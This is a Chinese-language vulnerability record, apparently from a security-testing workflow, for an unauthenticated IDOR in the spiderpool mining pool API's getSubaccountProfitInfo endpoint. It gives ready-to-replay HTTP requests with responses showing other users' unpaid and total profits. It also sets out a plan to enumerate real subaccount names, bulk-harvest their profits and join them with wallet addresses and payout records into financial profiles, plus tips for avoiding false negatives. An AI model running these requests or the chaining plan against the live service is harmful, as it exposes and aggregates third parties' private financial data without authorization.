# spiderpool GET /v1/subaccount/getSubaccountProfitInfo 未鉴权读取任意子账号利润

> 本条 code: `spiderpool-getsubaccountprofitinfo-unauth-profit-idor`（finding_id 1703）
> 同族整族总条目：`spiderpool-api-subaccount-unauth-idor-hashrate-wallet`（id 1182，覆盖 hashrate / 钱包 / 出金流水 / 双 oracle 枚举）。
> 本端点不在总条目清单内，故独立登记，复用时两者配合。

## 0. 一句话

`GET /v1/subaccount/getSubaccountProfitInfo` 没有任何鉴权，`subaccount` 完全由客户端指定，
服务端不校验调用方是否拥有该子账号 → 匿名按名字读取他人**未结算利润（unpaidProfit）**与
**累计利润（totalProfit）**。带真实会话重放与匿名结果逐字节一致，与调用方身份无关。

## 1. 前置条件

- HTTPS 可达 `api.spiderpool.com`（或其源站 IP + Host 头）。
- 无需账号 / Cookie / Session / Token / Authorization / 签名。
- 本机有 TUN/全局代理：curl `--noproxy '*'`，python requests `trust_env=False` + `verify=False`。
- 需要一个**已知有收益**的真实子账号名（如 admin、test1）做正例；随机名做阴性对照。

## 2. 复现（三发判定，缺一不可）

### 2.1 正例：真实子账号 admin

```http
GET /v1/subaccount/getSubaccountProfitInfo?subaccount=admin&coin=btc HTTP/1.1
Host: api.spiderpool.com
User-Agent: Mozilla/5.0
Accept: application/json
```

```http
HTTP/1.1 200
{"code":"SUCCESS","data":{
  "freezeProfit":0,
  "coinPrice":{"cny":497843,"usd":74644},
  "subaccountType":1,
  "unpaidProfit":0.00007668805117848152,
  "totalProfit":0.00007687805117848152,
  "yesterdayProfit":0E-20,
  "dayEstimateProfit":0
}}
```

### 2.2 换账号：数值不同 ⇒ 按 subaccount 定向取数

```http
GET /v1/subaccount/getSubaccountProfitInfo?subaccount=test1&coin=btc HTTP/1.1
Host: api.spiderpool.com
```

```http
HTTP/1.1 200
{"code":"SUCCESS","data":{
  "unpaidProfit":0.00040449022528021596,
  "totalProfit":0.00040449022528021596,
  ...
}}
```

### 2.3 阴性对照：不存在子账号全 0

```http
GET /v1/subaccount/getSubaccountProfitInfo?subaccount=zzzz9999ns&coin=btc HTTP/1.1
Host: api.spiderpool.com
```

```http
HTTP/1.1 200
{"code":"SUCCESS","data":{
  "freezeProfit":0,
  "unpaidProfit":0,
  "totalProfit":0,
  "yesterdayProfit":0
}}
```

### 2.4 身份无关性（可选，一发即可）

带同一真实登录会话（Cookie/Token 齐全）重放 admin / test1，响应与匿名**逐字节一致**
（同 223B、字段值完全相同）→ 应用层没做鉴权，不是 CF/Cookie 层放行。

## 3. 判据

- 命中：`HTTP 200` + `code=SUCCESS` + `unpaidProfit` / `totalProfit` 为非 0 高精度小数。
- 越权成立：同刻换不同真实 `subaccount` 数值不同；随机名返回全 0。
- 数值是 float 长小数（如 0.00007668805117848152），**不要四舍五入或格式化输出**，否则差异看不出来。

## 4. 组合利用

1. 子账号名来源：本任务已用双 oracle 枚举出 33 个真实子账号（见 id=1182 第 10 节）；
   `getSubaccountInfoByCoin?subaccount=<name>&coin=btc` 的 walletAddress 非空可判定存在；
   `realHashRate` 的 `lastShareTime != secondTimestamp` 为第二 oracle。
2. 用本接口按名单批量取利润，汇总可得全站未结算/累计收益量级。
3. 叠加 `queryPaymentRecord`（出金流水）与钱包地址，形成「子账号 → 钱包 → 利润 → 出金」完整财务画像。
4. `coin` 可替换其他币种重复请求。

## 5. 失败排查（常见假阴性）

1. **参数大小写**：本接口必须全小写 `subaccount`；`/v1/sp/hashrate/*` 才是驼峰 `subAccount`。传错不报错、返回全 0。
2. **名字无收益**：不存在的名字或从未产生收益的账号都返回 0，必须用已知有收益账号（admin/test1）做正例对照。
3. **代理/CF 拦截页**：返回 HTML 而非 JSON，先看响应体前缀；加 `--noproxy '*'`。
4. **只打 www**：数据面在 `api.spiderpool.com`，与 `www.spiderpool.com` 鉴权/限流不同。

## 6. 证据索引

- 原始报文：`i67814/probe2.jsonl`（label=`profitInfo-noauth` / `profitInfo-auth`）。
- 环境：2026-11-10 17:20 左右，Windows 执行机 python3.13 requests，经 Cloudflare 前置 `https://api.spiderpool.com`。
- finding_id：1703（finding_checks.verdict=verified，findings.status=confirmed）。